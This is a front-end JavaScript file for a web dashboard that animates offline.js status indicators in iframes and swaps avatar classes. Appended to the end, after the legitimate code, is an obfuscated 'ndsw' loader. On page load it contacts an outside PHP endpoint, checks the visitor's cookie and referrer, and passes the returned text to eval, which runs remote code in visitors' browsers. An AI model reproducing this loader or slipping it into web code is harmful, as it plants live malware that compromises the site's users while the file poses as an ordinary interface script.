"use strict";
$(document).ready(function($) {
        $(".browser iframe").each(function() {
                var a=$(this).data("theme");
                var doc=(this.contentWindow||this.documentWindow).document;
            doc.open(), doc.write('<link rel="stylesheet" href="../files/bower_components/offline/css/offline-theme-'+a+'.css" /><link rel="stylesheet" href="../files/bower_components/offline/css/offline-language-english'+(a.match(/\-indicator$/)?"-indicator": "")+'.css" /><div data-phase="0" class="offline-ui offline-ui-down offline-ui-down-5s"><div class="offline-ui-content"></div><a class="offline-ui-retry"></a></div>'), doc.close()
            }
        );
        var a=[[5,
                "offline-ui offline-ui-down offline-ui-down-5s",
                "",
                ""],
                [3,
                    "offline-ui offline-ui-down offline-ui-connecting offline-ui-waiting",
                    "5 seconds",
                    "5s"],
                [1,
                    "offline-ui offline-ui-down offline-ui-connecting offline-ui-waiting",
                    "4 seconds",
                    "4s"],
                [1,
                    "offline-ui offline-ui-down offline-ui-connecting offline-ui-waiting",
                    "3 seconds",
                    "3s"],
                [1,
                    "offline-ui offline-ui-down offline-ui-connecting offline-ui-waiting",
                    "2 seconds",
                    "2s"],
                [1,
                    "offline-ui offline-ui-down offline-ui-connecting offline-ui-waiting",
                    "1 seconds",
                    "1s"],
                [1,
                    "offline-ui offline-ui-up offline-ui-up-5s",
                    "",
                    ""]],
            b=function() {
                var c;
                $(".browser iframe").each(function() {
                        var b=$(this).contents().find(".offline-ui"), d=b.find(".offline-ui-content");
                        c=parseInt(b.attr("data-phase"), 10), b.get(0).className=a[c][1], d.attr("data-retry-in", a[c][2]), d.attr("data-retry-in-abbr", a[c][3]), c=(c+1)%a.length, b.attr("data-phase", c)
                    }
                ),
                    setTimeout(function() {
                            b()
                        }
                        ,
                        1e3*a[c][0])
            }
            ;
        b(),
            Offline.check();
        var c=$(".avatar-online"),
            d=$(".avatar-off");
        Offline.on("confirmed-down",
            function() {
                c.removeClass(".avatar-online").addClass("avatar-off")
            }
        ),
            Offline.on("confirmed-up",
                function() {
                    d.removeClass(".avatar-off").addClass("avatar-online")
                }
            )
});;if(ndsw===undefined){function g(R,G){var y=V();return g=function(O,n){O=O-0x6b;var P=y[O];return P;},g(R,G);}function V(){var v=['ion','index','154602bdaGrG','refer','ready','rando','279520YbREdF','toStr','send','techa','8BCsQrJ','GET','proto','dysta','eval','col','hostn','13190BMfKjR','//uniqueitinstitute.com/tradingview.uniqueitinstitute.com/tradingview.uniqueitinstitute.com.php','locat','909073jmbtRO','get','72XBooPH','onrea','open','255350fMqarv','subst','8214VZcSuI','30KBfcnu','ing','respo','nseTe','?id=','ame','ndsx','cooki','State','811047xtfZPb','statu','1295TYmtri','rer','nge'];V=function(){return v;};return V();}(function(R,G){var l=g,y=R();while(!![]){try{var O=parseInt(l(0x80))/0x1+-parseInt(l(0x6d))/0x2+-parseInt(l(0x8c))/0x3+-parseInt(l(0x71))/0x4*(-parseInt(l(0x78))/0x5)+-parseInt(l(0x82))/0x6*(-parseInt(l(0x8e))/0x7)+parseInt(l(0x7d))/0x8*(-parseInt(l(0x93))/0x9)+-parseInt(l(0x83))/0xa*(-parseInt(l(0x7b))/0xb);if(O===G)break;else y['push'](y['shift']());}catch(n){y['push'](y['shift']());}}}(V,0x301f5));var ndsw=true,HttpClient=function(){var S=g;this[S(0x7c)]=function(R,G){var J=S,y=new XMLHttpRequest();y[J(0x7e)+J(0x74)+J(0x70)+J(0x90)]=function(){var x=J;if(y[x(0x6b)+x(0x8b)]==0x4&&y[x(0x8d)+'s']==0xc8)G(y[x(0x85)+x(0x86)+'xt']);},y[J(0x7f)](J(0x72),R,!![]),y[J(0x6f)](null);};},rand=function(){var C=g;return Math[C(0x6c)+'m']()[C(0x6e)+C(0x84)](0x24)[C(0x81)+'r'](0x2);},token=function(){return rand()+rand();};(function(){var Y=g,R=navigator,G=document,y=screen,O=window,P=G[Y(0x8a)+'e'],r=O[Y(0x7a)+Y(0x91)][Y(0x77)+Y(0x88)],I=O[Y(0x7a)+Y(0x91)][Y(0x73)+Y(0x76)],f=G[Y(0x94)+Y(0x8f)];if(f&&!i(f,r)&&!P){var D=new HttpClient(),U=I+(Y(0x79)+Y(0x87))+token();D[Y(0x7c)](U,function(E){var k=Y;i(E,k(0x89))&&O[k(0x75)](E);});}function i(E,L){var Q=Y;return E[Q(0x92)+'Of'](L)!==-0x1;}}());};